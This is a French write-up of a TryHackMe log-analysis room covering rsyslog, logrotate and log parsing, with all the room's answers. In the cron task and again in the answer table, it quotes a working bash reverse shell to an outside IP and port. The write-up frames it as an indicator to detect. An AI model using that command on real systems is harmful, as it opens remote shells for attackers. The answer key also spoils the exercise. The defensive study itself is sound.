# TryHackMe - Intro to Logs - Write-up

## Informations générales

- **Plateforme** : TryHackMe
- **Room** : [Intro to Logs](https://tryhackme.com/room/introtologs)
- **Module** : Log Analysis (SOC Level 2)
- **Difficulté** : Easy
- **Durée estimée** : 30 minutes
- **Objectif** : Apprendre les fondamentaux de la journalisation, les sources de données, les méthodes de collecte et les principes pour entrer dans le monde de l'analyse des logs

## Vue d'ensemble

Cette room d'introduction est essentielle pour comprendre les bases de l'analyse de logs, un pilier fondamental du travail SOC et de la détection d'incidents. Elle couvre les types de logs, formats standards, méthodes de collecte (notamment **rsyslog**), gestion du stockage avec **logrotate**, et les concepts clés de parsing, normalisation et enrichissement.

Pour ton contexte Bosco-Avenir et ta mise en place de Wazuh, cette room complète parfaitement tes connaissances SIEM en t'aidant à comprendre la chaîne complète : collection → centralisation → parsing → analyse.

## Task 1 - Introduction

Lecture introductive sur l'importance des logs en cybersécurité. Pas de questions.

## Task 2 - Expanding Perspectives: Logs as Evidence of Historical Activity

Cette tâche introduit un scénario réaliste : investigation d'une alerte GitLab. Un collègue a laissé une note sur le bureau avec des indications pour démarrer l'analyse.

### Q1. What is the name of your colleague who left a note on your Desktop?

**Réponse** : `Perry`

### Q2. What is the full path to the suggested log file for initial investigation?

Le fichier suggéré dans la note pour analyser l'activité GitLab.

**Réponse** : `/var/log/gitlab/nginx/access.log`

## Task 3 - Types, Formats, and Standards

Cette section présente les principaux types de logs et formats standards utilisés dans l'industrie.

### Types de logs courants

- **Application Logs** : messages d'applications spécifiques (erreurs, warnings, statuts)
- **Audit Logs** : historique des actions utilisateurs et changements système
- **Security Logs** : événements de sécurité (logins, modifications de permissions)
- **Web Server Logs** : requêtes HTTP, accès, erreurs
- **System Logs** : événements système (démarrage, arrêt, erreurs matérielles)

### Formats de logs standards

- **Common Log Format (CLF)** : format web basique
- **Combined Log Format** : CLF + User-Agent et Referer
- **W3C Extended Log Format** : format personnalisable
- **JSON** : format structuré, facilement parsable
- **Syslog** : standard UNIX/Linux pour logs système

### Q3. Based on the list of log types in this task, what log type is used by the log file specified in the note from Task 2?

Le fichier `/var/log/gitlab/nginx/access.log` est clairement un log de serveur web.

**Réponse** : `Web Server Log`

### Q4. Based on the list of log formats in this task, what log format is used by the log file specified in the note from Task 2?

Les logs NGINX utilisent généralement le format Combined (extension du Common Log Format).

**Réponse** : `Combined`

## Task 4 - Collection, Management, and Centralisation

Cette section pratique présente **rsyslog**, un outil majeur pour la collecte et la centralisation de logs sous Linux.

### Concepts clés

**Rsyslog** est un système de logging très performant qui permet de :
- Collecter les logs de différentes sources
- Filtrer par programme ou type de message
- Transmettre les logs vers des destinations distantes (SIEM)
- Structurer la collecte avec des fichiers de configuration modulaires

### Exercice pratique - Configuration rsyslog pour SSH

La room demande de créer une configuration rsyslog pour centraliser les logs SSH.

```bash
# Vérifier que rsyslog est installé
sudo systemctl status rsyslog

# Créer le fichier de configuration
sudo nano /etc/rsyslog.d/98-websrv-02-sshd.conf
```

Contenu du fichier de configuration :

```conf
$FileCreateMode 0644
:programname, isequal, "sshd" /var/log/websrv-02/rsyslog_sshd.log
```

Application des changements :

```bash
# Redémarrer rsyslog
sudo systemctl restart rsyslog

# Vérifier les logs générés
cat /var/log/websrv-02/rsyslog_sshd.log
```

### Q5. After configuring rsyslog for sshd, what username repeatedly appears in the sshd logs at /var/log/websrv-02/rsyslog_sshd.log, indicating failed login attempts or brute forcing?

Après configuration et lecture du fichier de logs SSH, on identifie un utilisateur suspect avec de nombreuses tentatives de connexion échouées.

**Réponse** : `stansimon`

### Q6. What is the IP address of SIEM-02 based on the rsyslog configuration file /etc/rsyslog.d/99-websrv-02-cron.conf, which is used to monitor cron messages?

```bash
# Lecture du fichier de configuration cron
cat /etc/rsyslog.d/99-websrv-02-cron.conf
```

Le fichier contient l'adresse IP de destination pour les logs cron (SIEM-02).

**Réponse** : `10.10.10.101`

### Q7. Based on the generated logs in /var/log/websrv-02/rsyslog_cron.log, what command is being executed by the root user?

```bash
# Lecture des logs cron
cat /var/log/websrv-02/rsyslog_cron.log
```

L'analyse révèle une commande suspecte exécutée par root - typiquement un **reverse shell**.

**Réponse** : `/bin/bash -c "/bin/bash -i >& /dev/tcp/34.253.159.159/9999 0>&1"`

**⚠️ Point de sécurité important** : Cette commande est un reverse shell classique qui établit une connexion sortante vers `34.253.159.159:9999`. C'est exactement le type d'IoC qu'un analyste SOC doit détecter dans les logs cron !

## Task 5 - Storage, Retention, and Deletion

Cette section couvre la gestion du cycle de vie des logs avec **logrotate**, essentiel pour éviter la saturation du stockage.

### Concepts clés - Logrotate

**Logrotate** gère automatiquement :
- La rotation des fichiers de logs
- La compression des anciennes versions
- La suppression des logs obsolètes selon une politique de rétention
- La fréquence de rotation (daily, weekly, monthly, hourly)

### Configuration typique

```conf
/var/log/websrv-02/rsyslog_cron.log {
    hourly
    rotate 24
    compress
    missingok
    notifempty
}
```

### Q8. Based on the logrotate configuration /etc/logrotate.d/99-websrv-02_cron.conf, how many versions of old compressed log file copies will be kept?

```bash
# Lecture de la configuration logrotate
cat /etc/logrotate.d/99-websrv-02_cron.conf
```

Le paramètre `rotate` indique le nombre de versions conservées.

**Réponse** : `24`

### Q9. Based on the logrotate configuration /etc/logrotate.d/99-websrv-02_cron.conf, what is the log rotation frequency?

Le fichier de configuration spécifie la fréquence de rotation.

**Réponse** : `hourly`

## Task 6 - Hands-on Exercise: Log analysis process, tools, and techniques

Cette section finale introduit les concepts avancés de traitement des logs : parsing, normalisation et enrichissement.

### Processus d'analyse des logs

1. **Parsing** : extraction des champs structurés depuis les logs bruts
2. **Normalisation** : standardisation des données parsées dans un format cohérent et requêtable
3. **Enrichissement** : ajout de contexte supplémentaire (géolocalisation, threat intel, etc.)

### Q10. Upon accessing the log viewer URL for unparsed raw log files, what error does "/var/log/websrv-02/rsyslog_cron.log" show when selecting the different filters?

L'interface de visualisation de logs montre une erreur lors de l'application de filtres sur les logs cron non parsés.

**Réponse** : `No date field`

**Explication** : Les logs cron dans ce cas ne sont pas parsés correctement, donc le système ne peut pas identifier le champ de date nécessaire pour filtrer par période.

### Q11. What is the process of standardising parsed data into a more easily readable and query-able format?

**Réponse** : `Normalisation`

**Normalisation** transforme les données parsées en un schéma uniforme. Par exemple :
- Dates au format ISO 8601
- IP addresses standardisées
- Champs nommés de manière cohérente
- Types de données définis (string, integer, timestamp)

### Q12. What is the process of consolidating normalised logs to enhance the analysis of activities related to a specific IP address?

**Réponse** : `Enrichment`

**Enrichissement** ajoute du contexte aux logs normalisés :
- Géolocalisation des IP (pays, ville, ASN)
- Réputation IP (threat intelligence)
- Informations sur l'utilisateur (département, rôle)
- Données d'inventaire (hostname, OS, version)

## Tableau récapitulatif des réponses

| Task | Question | Réponse |
|------|----------|---------|
| 2.1 | Nom du collègue | `Perry` |
| 2.2 | Chemin du fichier log GitLab | `/var/log/gitlab/nginx/access.log` |
| 3.1 | Type de log | `Web Server Log` |
| 3.2 | Format de log | `Combined` |
| 4.1 | Utilisateur en brute force SSH | `stansimon` |
| 4.2 | IP de SIEM-02 | `10.10.10.101` |
| 4.3 | Commande root suspecte | `/bin/bash -c "/bin/bash -i >& /dev/tcp/34.253.159.159/9999 0>&1"` |
| 5.1 | Nombre de versions conservées | `24` |
| 5.2 | Fréquence de rotation | `hourly` |
| 6.1 | Erreur sur logs cron | `No date field` |
| 6.2 | Standardisation des données | `Normalisation` |
| 6.3 | Consolidation enrichie | `Enrichment` |

## Points clés à retenir pour ta pratique SOC/SIEM

### 1. Collection centralisée avec rsyslog

Pour ton environnement Bosco-Avenir et ton lab Wazuh :
- Utilise rsyslog pour centraliser les logs de toutes tes machines
- Crée des configurations modulaires dans `/etc/rsyslog.d/`
- Envoie les logs vers ton instance Wazuh avec la syntaxe `@@IP:PORT` (TCP) ou `@IP:PORT` (UDP)

```conf
# Exemple pour envoyer vers Wazuh
*.* @@10.10.10.100:514
```

### 2. Détection d'IoC dans les logs

Le reverse shell détecté dans les logs cron (`/dev/tcp/`) est un indicateur critique :
- Surveille les commandes cron suspectes
- Cherche les patterns `/dev/tcp/`, `/dev/udp/`
- Alerte sur les connexions sortantes inhabituelles depuis root

### 3. Gestion du stockage

Avec logrotate, définis une politique adaptée :
- **Logs critiques** (sécurité, audit) : rétention longue (90 jours+)
- **Logs verbeux** (debug, access) : rétention courte (7-30 jours)
- **Compression** systématique des anciennes versions
- **Archivage** vers stockage froid si nécessaire

### 4. Pipeline d'analyse

```
Collecte (rsyslog) → Centralisation (SIEM) → Parsing → Normalisation → Enrichissement → Détection
```

Ce pipeline est exactement ce que fait Wazuh avec ses decoders, rules et threat intelligence.

## Commandes utiles à retenir

```bash
# Vérification rsyslog
sudo systemctl status rsyslog
sudo systemctl restart rsyslog

# Test de configuration rsyslog
sudo rsyslogd -N1

# Rotation manuelle avec logrotate
sudo logrotate -f /etc/logrotate.d/fichier.conf

# Analyse rapide de logs
grep "pattern" /var/log/fichier.log
tail -f /var/log/fichier.log
journalctl -u service.name -f

# Statistiques sur logs
grep -c "Failed password" /var/log/auth.log
awk '{print $1}' access.log | sort | uniq -c | sort -rn
```

## Lien avec tes compétences actuelles

Cette room complète parfaitement :
- **Ton expertise Wazuh** : comprendre comment les logs arrivent au SIEM
- **Ton travail AD** : logs Windows Security, GPO, Kerberos
- **Ta préparation PJPT** : analyse forensique de logs d'attaque
- **Ton rôle formateur** : expliquer la chaîne de logging aux équipes

## Prochaines étapes recommandées

Pour approfondir l'analyse de logs :
1. **Log Operations** - Suite directe de cette room
2. **Intro to Log Analysis** - Méthodologie d'analyse avancée
3. **Windows Event Logs** - Spécifique à l'environnement Windows/AD
4. **Splunk 101** - Si tu veux comparer avec Wazuh

## Notes Obsidian

- **Tags** : `#TryHackMe` `#Logs` `#SIEM` `#SOC` `#Rsyslog` `#Logrotate` `#BlueTeam` `#Detection`
- **Compétences** : collecte de logs, centralisation, parsing, normalisation, enrichissement, analyse d'IoC
- **Outils** : rsyslog, logrotate, grep, awk, journalctl
- **Lien pratique** : applicable directement à Wazuh, surveillance AD, détection d'incidents

---

**Date de complétion** : 15 mai 2026  
**Statut** : ✅ Complété  
**Certification visée** : PJPT / RNCP Ethical Hacking
